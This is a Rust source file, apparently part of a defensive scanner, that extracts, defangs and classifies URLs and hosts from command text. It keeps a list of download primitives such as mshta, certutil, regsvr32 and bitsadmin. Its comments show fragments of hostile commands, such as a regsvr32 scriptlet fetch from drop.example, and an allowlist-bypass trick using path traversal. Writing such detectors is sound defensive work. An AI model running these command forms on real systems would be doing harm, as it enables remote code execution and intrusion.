use std::collections::HashSet;
use std::net::{Ipv4Addr, Ipv6Addr};

use crate::allowlist::{
    PASTE_OR_RAW_HOSTS, URL_SHORTENERS, is_allowlisted_installer, is_webhook_sink,
};
use crate::types::{ExtractedUrl, UrlClassification};

const DOWNLOAD_COMMANDS: &[&str] = &[
    "irm",
    "iwr",
    "invoke-restmethod",
    "invoke-webrequest",
    "downloadstring",
    "downloadfile",
    "downloaddata",
    "start-bitstransfer",
    "curl",
    "curl.exe",
    "wget",
    "wget.exe",
    "mshta",
    "mshta.exe",
    "certutil",
    "certutil.exe",
    "bitsadmin",
    "bitsadmin.exe",
    "regsvr32",
    "regsvr32.exe",
    "msiexec",
    "msiexec.exe",
    "finger",
    "finger.exe",
    "nslookup",
    "nslookup.exe",
    "resolve-dnsname",
];

const NON_TLD_FILE_EXTENSIONS: &[&str] = &[
    "exe", "dll", "ps1", "psm1", "bat", "cmd", "vbs", "hta", "sct", "msi", "msp", "txt", "log",
    "json", "yaml", "yml", "toml", "lock", "md", "xml", "csv", "ini", "cfg", "conf", "env", "bak",
    "tmp", "out", "bin", "dat", "db", "sqlite", "zip", "tar", "gz", "tgz", "xz", "bz2", "7z",
    "rar", "pdf", "png", "jpg", "jpeg", "gif", "svg", "webp", "mp3", "mp4", "wav", "html", "htm",
    "css", "js", "jsx", "ts", "tsx", "py", "rb", "go", "java", "c", "h", "cpp", "hpp", "pem",
    "key", "crt", "pub", "iso", "dmg", "deb", "rpm", "apk",
];

/// Defang a hostname (`syslog.example` -> `syslog[.]example`).
pub fn defang_host(host: &str) -> String {
    host.replace('.', "[.]")
}

/// Defang a full URL (`https://syslog.example/p` -> `hxxps://syslog[.]example/p`).
pub fn defang_url(url: &str) -> String {
    let lower = url.to_ascii_lowercase();
    let (scheme_defanged, rest) = if let Some(r) = lower.strip_prefix("https://") {
        ("hxxps://", &url[url.len() - r.len()..])
    } else if let Some(r) = lower.strip_prefix("http://") {
        ("hxxp://", &url[url.len() - r.len()..])
    } else if let Some(r) = lower.strip_prefix("ftp://") {
        ("fxp://", &url[url.len() - r.len()..])
    } else {
        ("", url)
    };
    if let Some(slash) = rest.find('/') {
        format!(
            "{}{}{}",
            scheme_defanged,
            defang_host(&rest[..slash]),
            &rest[slash..]
        )
    } else {
        format!("{}{}", scheme_defanged, defang_host(rest))
    }
}

/// Extract normalized URLs and bare-domain arguments to download primitives.
pub(crate) fn extract_urls(text: &str) -> Vec<ExtractedUrl> {
    let mut results: Vec<ExtractedUrl> = Vec::new();
    let mut seen_norm: HashSet<String> = HashSet::new();

    // 1. Explicit scheme URLs (`http://`, `https://`, `ftp://`)
    extract_explicit_urls(text, &mut results, &mut seen_norm);

    // 2. Bare domains passed to download primitives (e.g., `irm ("syslog.example")` or `mshta drop.example/a`)
    extract_bare_download_targets(text, &mut results, &mut seen_norm);

    // 3. Remote WebDAV / SMB UNC paths (e.g., `\\drop.example\dav\patch.exe` or `\\198.51.100.42@80\share\run.bat`)
    extract_unc_targets(text, &mut results, &mut seen_norm);

    results
}

fn extract_explicit_urls(
    text: &str,
    results: &mut Vec<ExtractedUrl>,
    seen_norm: &mut HashSet<String>,
) {
    let lower = text.to_ascii_lowercase();
    let mut pos = 0;

    while pos < lower.len() {
        let next = find_next_scheme(&lower[pos..]);
        let Some((rel, scheme_len)) = next else {
            break;
        };
        let start = pos + rel;
        let mut end = start + scheme_len;
        let bytes = text.as_bytes();
        while end < bytes.len() && is_url_byte(bytes[end]) {
            end += 1;
        }
        let raw = trim_url_trailing(&text[start..end]);
        if raw.len() > scheme_len {
            if let Some(item) = classify_url(raw, None) {
                if seen_norm.insert(item.normalized.clone()) {
                    results.push(item);
                }
            }
        }
        pos = end.max(start + scheme_len);
    }
}

/// Finds the next `https://`, `http://` or `ftp://` in one forward pass. (Searching for each scheme
/// separately rescans the whole input per URL whenever one of them is absent.)
fn find_next_scheme(lower: &str) -> Option<(usize, usize)> {
    lower.match_indices("://").find_map(|(sep, _)| {
        ["https", "http", "ftp"]
            .iter()
            .find(|scheme| lower[..sep].ends_with(*scheme))
            .map(|scheme| (sep - scheme.len(), scheme.len() + 3))
    })
}

fn extract_bare_download_targets(
    text: &str,
    results: &mut Vec<ExtractedUrl>,
    seen_norm: &mut HashSet<String>,
) {
    // Tokenize loosely on whitespace and grouping chars `( ) , ; |`
    let tokens: Vec<&str> = text
        .split(|c: char| c.is_ascii_whitespace() || matches!(c, '(' | ')' | ';' | '|' | ','))
        .map(|t| t.trim_matches(|c| matches!(c, '"' | '\'' | '`' | '<' | '>')))
        .filter(|t| !t.is_empty())
        .collect();

    for (idx, tok) in tokens.iter().enumerate() {
        let tok_lower = tok.to_ascii_lowercase();
        let is_dl = DOWNLOAD_COMMANDS.contains(&tok_lower.as_str())
            || tok_lower.ends_with(".downloadstring")
            || tok_lower.ends_with(".downloadfile")
            || tok_lower.ends_with(".downloaddata")
            || tok_lower.starts_with("/i:");

        if !is_dl {
            continue;
        }

        // Handle `/i:host/path` directly (e.g. `regsvr32 /s /n /u /i:drop.example/a.sct scrobj.dll`)
        if let Some(target) = tok_lower.strip_prefix("/i:") {
            if !target.contains("://") && looks_like_bare_host_or_url(target) {
                let raw_target = &tok[3..];
                if let Some(item) = classify_url(raw_target, Some("http")) {
                    if seen_norm.insert(item.normalized.clone()) {
                        results.push(item);
                    }
                }
            }
            continue;
        }

        // Look ahead up to 8 tokens for the target URL/host (skipping flags like `-fsSL`, `-Uri`, `-o`, etc.)
        let mut skip_next = false;
        for cand in tokens.iter().skip(idx + 1).take(8) {
            if skip_next {
                skip_next = false;
                continue;
            }
            let cand_lower = cand.to_ascii_lowercase();
            // Stop at shell operators or another command
            if matches!(cand_lower.as_str(), "&&" | "||" | "&" | "iex" | "sh" | "bash") {
                break;
            }
            // Skip flags; flags that take a non-URL argument skip the following token
            if cand.starts_with('-') || cand.starts_with('/') {
                let is_combined_curl_o = matches!(tok_lower.as_str(), "curl" | "curl.exe")
                    && cand.starts_with('-')
                    && !cand.starts_with("--")
                    && cand.ends_with('o')
                    && cand.len() > 2
                    && cand[1..].bytes().all(|b| b.is_ascii_alphabetic());
                let is_combined_wget_o = matches!(tok_lower.as_str(), "wget" | "wget.exe")
                    && cand.starts_with('-')
                    && !cand.starts_with("--")
                    && cand.ends_with('O')
                    && cand.len() >= 2
                    && cand[1..].bytes().all(|b| b.is_ascii_alphabetic());
                let is_wget_dir_prefix =
                    matches!(tok_lower.as_str(), "wget" | "wget.exe") && *cand == "-P";
                if is_combined_curl_o
                    || is_combined_wget_o
                    || is_wget_dir_prefix
                    || matches!(
                        cand_lower.as_str(),
                        "-o" | "--output"
                            | "--output-dir"
                            | "--output-document"
                            | "--directory-prefix"
                            | "-h"
                            | "--header"
                            | "-a"
                            | "--user-agent"
                            | "--proto"
                            | "-u"
                            | "--user"
                            | "-x"
                            | "--request"
                            | "-d"
                            | "--data"
                            | "-outfile"
                            | "-outvariable"
                            | "-ov"
                            | "-method"
                            | "-type"
                            | "-q"
                            | "-querytype"
                    )
                {
                    skip_next = true;
                }
                continue;
            }
            if cand_lower.contains("://") {
                // Already handled by explicit URL extractor
                break;
            }
            // Handle `finger user@host` targets (CrashFix / NexShield)
            if matches!(tok_lower.as_str(), "finger" | "finger.exe") {
                if let Some((_, host_after_at)) = cand.split_once('@') {
                    if looks_like_bare_host_or_url(host_after_at) {
                        if let Some(item) = classify_url(host_after_at, Some("finger")) {
                            if seen_norm.insert(item.normalized.clone()) {
                                results.push(item);
                            }
                        }
                        break;
                    }
                }
            }
            if looks_like_bare_host_or_url(cand) {
                if let Some(item) = classify_url(cand, Some("http")) {
                    if seen_norm.insert(item.normalized.clone()) {
                        results.push(item);
                    }
                }
                break;
            }
        }
    }
}

fn extract_unc_targets(
    text: &str,
    results: &mut Vec<ExtractedUrl>,
    seen_norm: &mut HashSet<String>,
) {
    let bytes = text.as_bytes();
    let mut i = 0usize;
    while i + 3 < bytes.len() {
        if bytes[i] == b'\\' && bytes[i + 1] == b'\\' {
            let prev_ok = i == 0 || !bytes[i - 1].is_ascii_alphanumeric();
            if prev_ok {
                let mut end = i + 2;
                while end < bytes.len()
                    && !bytes[end].is_ascii_whitespace()
                    && !matches!(bytes[end], b'"' | b'\'' | b')' | b';' | b'|' | b'&')
                {
                    end += 1;
                }
                let unc = &text[i + 2..end];
                if let Some((host_raw, share_rest)) = unc.split_once('\\') {
                    if !share_rest.is_empty() {
                        // WebDAV UNC supports `host@80` or `host@SSL@443`
                        let host_clean = host_raw.split('@').next().unwrap_or(host_raw);
                        if looks_like_bare_host_or_url(host_clean) && !is_private_unc_host(host_clean) {
                            let target = format!("{}/{}", host_clean, share_rest.replace('\\', "/"));
                            if let Some(item) = classify_url(&target, Some("smb")) {
                                if seen_norm.insert(item.normalized.clone()) {
                                    results.push(item);
                                }
                            }
                        }
                    }
                }
                i = end;
                continue;
            }
        }
        i += 1;
    }
}

pub(crate) fn is_private_unc_host(host: &str) -> bool {
    let lower = host.to_ascii_lowercase();
    if lower == "localhost" || lower.ends_with(".local") || lower.ends_with(".lan") || lower.ends_with(".internal") {
        return true;
    }
    if let Ok(ip) = host.parse::<Ipv4Addr>() {
        return ip.is_private() || ip.is_loopback() || ip.is_link_local();
    }
    false
}

pub(crate) fn looks_like_bare_host_or_url(cand: &str) -> bool {
    if cand.len() < 4 || cand.len() > 255 {
        return false;
    }
    if cand.starts_with('.') || cand.starts_with('/') || cand.starts_with('\\') || cand.starts_with('$') {
        return false;
    }
    let host_part = cand.split(['/', '?', '#']).next().unwrap_or("");
    let host_no_port = host_part.split(':').next().unwrap_or("");
    if host_no_port.is_empty() || !host_no_port.contains('.') {
        return false;
    }
    if host_no_port.parse::<Ipv4Addr>().is_ok() {
        return true;
    }
    // Validate DNS labels
    let labels: Vec<&str> = host_no_port.split('.').collect();
    if labels.len() < 2 {
        return false;
    }
    for label in &labels {
        if label.is_empty() || label.len() > 63 || label.starts_with('-') || label.ends_with('-') {
            return false;
        }
        if !label.bytes().all(|b| b.is_ascii_alphanumeric() || b == b'-') {
            return false;
        }
    }
    let tld = labels.last().unwrap().to_ascii_lowercase();
    if tld.len() < 2 || tld.len() > 15 || !tld.bytes().all(|b| b.is_ascii_alphabetic()) {
        return false;
    }
    // Reject obvious local filenames (`payload.exe`, `script.ps1`, `config.json`, etc.)
    if NON_TLD_FILE_EXTENSIONS.contains(&tld.as_str()) {
        return false;
    }
    // Require a real ICANN/Mozilla Public Suffix (or RFC 2606 reserved test TLD) so arbitrary
    // dotted identifiers like `json.tool`, `model.gguf`, or `config.toml` never look like domains.
    let is_rfc2606 = matches!(tld.as_str(), "example" | "test" | "invalid");
    let is_known_psl = psl::suffix(host_no_port.to_ascii_lowercase().as_bytes())
        .is_some_and(|s| s.is_known());
    if !is_rfc2606 && !is_known_psl {
        return false;
    }
    // Avoid mistaking PowerShell `.NET` type names like `Net.WebClient` or `System.Text.Encoding`
    if matches!(
        labels[0].to_ascii_lowercase().as_str(),
        "system" | "net" | "io" | "text" | "convert" | "diagnostics" | "microsoft"
    ) && !cand.contains('/')
    {
        return false;
    }
    true
}

fn classify_url(raw: &str, default_scheme: Option<&str>) -> Option<ExtractedUrl> {
    let explicit_scheme = raw.contains("://");
    let candidate = if explicit_scheme {
        raw.to_string()
    } else if let Some(s) = default_scheme {
        format!("{s}://{raw}")
    } else {
        return None;
    };

    // Reject path-traversal / backslash tricks on the raw URL before WHATWG normalization hides
    // them, so `raw.githubusercontent.com/nvm-sh/nvm/../../evil/x/main/a.sh` can never pass.
    let raw_lower = raw.to_ascii_lowercase();
    let raw_has_traversal =
        raw.contains("..") || raw_lower.contains("%2e") || raw.contains('\\');

    if let Ok(parsed) = url::Url::parse(&candidate) {
        let scheme = parsed.scheme();
        if !matches!(scheme, "http" | "https" | "ftp" | "smb" | "finger" | "dns") {
            return None;
        }
        let host_raw = parsed.host_str()?;
        let host = host_raw.trim_end_matches('.').to_ascii_lowercase();
        if host.is_empty()
            || (!explicit_scheme
                && !host.contains('.')
                && host != "localhost"
                && !host.contains(':'))
        {
            return None;
        }

        let has_userinfo = !parsed.username().is_empty() || parsed.password().is_some();
        let path_part = match (parsed.path(), parsed.query()) {
            ("/", None) if !raw.ends_with('/') => String::new(),
            (p, Some(q)) => format!("{p}?{q}"),
            (p, None) => p.to_string(),
        };
        let path_lower = parsed.path().to_ascii_lowercase();
        let normalized = format!("{scheme}://{host}{path_part}");
        let defanged = defang_url(&normalized);

        let is_ip = matches!(parsed.host(), Some(url::Host::Ipv4(_) | url::Host::Ipv6(_)))
            || is_raw_ip(&host);

        let classification = if is_webhook_sink(&host, &path_lower) {
            UrlClassification::WebhookSink
        } else if !has_userinfo
            && !raw_has_traversal
            && is_allowlisted_installer(scheme, &host, parsed.path())
        {
            UrlClassification::Allowlisted
        } else if is_ip {
            UrlClassification::RawIp
        } else if URL_SHORTENERS.contains(&host.as_str()) {
            UrlClassification::UrlShortener
        } else if PASTE_OR_RAW_HOSTS.contains(&host.as_str()) {
            UrlClassification::PasteOrRawHost
        } else {
            UrlClassification::Untrusted
        };

        return Some(ExtractedUrl {
            raw: raw.to_string(),
            normalized,
            host,
            defanged,
            classification,
        });
    }

    // Fallback for explicit-scheme shell-variable targets (`http://$h/a`) that are not RFC URLs.
    if !explicit_scheme {
        return None;
    }
    let idx = raw.find("://")?;
    let scheme = &raw[..idx];
    let after_scheme = &raw[idx + 3..];
    if after_scheme.is_empty() {
        return None;
    }
    let (authority, path) = match after_scheme.find(['/', '?', '#']) {
        Some(pos) => (&after_scheme[..pos], &after_scheme[pos..]),
        None => (after_scheme, ""),
    };
    let host_port = authority.rsplit('@').next().unwrap_or(authority);
    let host = host_port
        .split(':')
        .next()
        .unwrap_or(host_port)
        .trim_end_matches('.')
        .to_ascii_lowercase();
    if host.is_empty() {
        return None;
    }
    let normalized = format!("{}://{}{}", scheme.to_ascii_lowercase(), host, path);
    let defanged = defang_url(&normalized);
    let classification = if is_raw_ip(&host) {
        UrlClassification::RawIp
    } else {
        UrlClassification::Untrusted
    };
    Some(ExtractedUrl {
        raw: raw.to_string(),
        normalized,
        host,
        defanged,
        classification,
    })
}

fn is_raw_ip(host: &str) -> bool {
    if host.parse::<Ipv4Addr>().is_ok() || host.parse::<Ipv6Addr>().is_ok() {
        return true;
    }
    // Decimal/hex encoded IPv4 (e.g., `http://3232235777` or `0x7f000001`)
    if host.parse::<u32>().is_ok() {
        return true;
    }
    if host.starts_with("0x") && u32::from_str_radix(&host[2..], 16).is_ok() {
        return true;
    }
    false
}

pub(crate) fn is_url_byte(b: u8) -> bool {
    b.is_ascii_alphanumeric()
        || matches!(
            b,
            b'-' | b'.' | b'_' | b'~' | b':' | b'/' | b'?' | b'#' | b'[' | b']' | b'@' | b'!' | b'$' | b'&' | b'+' | b',' | b';' | b'=' | b'%'
        )
}

fn trim_url_trailing(s: &str) -> &str {
    s.trim_end_matches(|c| matches!(c, '.' | ',' | ';' | ')' | ']' | '}' | '"' | '\'' | '`'))
}
